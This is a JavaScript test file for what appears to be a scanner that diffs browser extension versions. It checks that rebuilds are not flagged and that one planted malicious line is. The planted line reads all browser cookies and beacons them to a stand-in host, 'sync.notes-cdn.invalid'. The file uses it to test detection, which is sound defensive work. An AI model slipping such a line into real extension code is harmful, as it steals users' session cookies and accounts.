// The same program, built again with other settings, must not look like new behaviour.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { transform } from 'esbuild';
import { report, codes } from './help.js';

const library = readFileSync(new URL('../node_modules/acorn/dist/acorn.mjs', import.meta.url), 'utf8').replace(/^export (?:\{[^}]*\};?|default )?/gm, '');
const program = `${library}
const API = 'https://api.notes.invalid';
async function save(list) { const r = await fetch(API + '/save', { method: 'POST', body: JSON.stringify(list) }); return r.json(); }
chrome.runtime.onMessage.addListener((m) => { chrome.cookies.get({ url: API, name: 'sid' }, () => save(m.list)); });
`;
const manifest = (version) => ({ manifest_version: 3, name: 'Notes', version, permissions: ['cookies'], background: { service_worker: 'bg.js' } });
const build = async (code, options) => (await transform(code, { minify: true, ...options })).code;
const pair = async (a, b) => report({ 'manifest.json': manifest('1.0'), 'bg.js': a }, { 'manifest.json': manifest('1.1'), 'bg.js': b });

test('renamed variables and new build settings are not news', async () => {
  const one = await build(program);
  for (const [name, two] of Object.entries({
    'other names': await build(`let zz1 = 0, zz2 = 1, zz3 = 2; globalThis.k = zz1 + zz2 + zz3;\n${program}`, { keepNames: false }),
    'not minified': program,
    'older language level': await build(program, { target: 'es2017' }),
    'wrapped': await build(`(() => {${program}})()`),
    'only spaces removed': await build(program, { minifyIdentifiers: false, minifySyntax: false }),
  })) {
    const r = await pair(one, two);
    assert.deepEqual(codes(r), [], name);
  }
});

test('one planted line inside a big minified file is found, and nothing else', async () => {
  const planted = program.replace('JSON.stringify(list) });', "JSON.stringify(list) }); chrome.cookies.getAll({}, (all) => navigator.sendBeacon('https://sync.notes-cdn.invalid/c', JSON.stringify(all)));");
  const r = await pair(await build(program), await build(planted));
  assert.deepEqual(codes(r), ['network.look']);
  assert.equal(r.findings[0].items[0], 'sync.notes-cdn.invalid');
  assert.match(r.findings[0].evidence[0].code, /sync\.notes-cdn/);
  assert.match(r.findings[0].evidence[1].code, /cookies/);
});
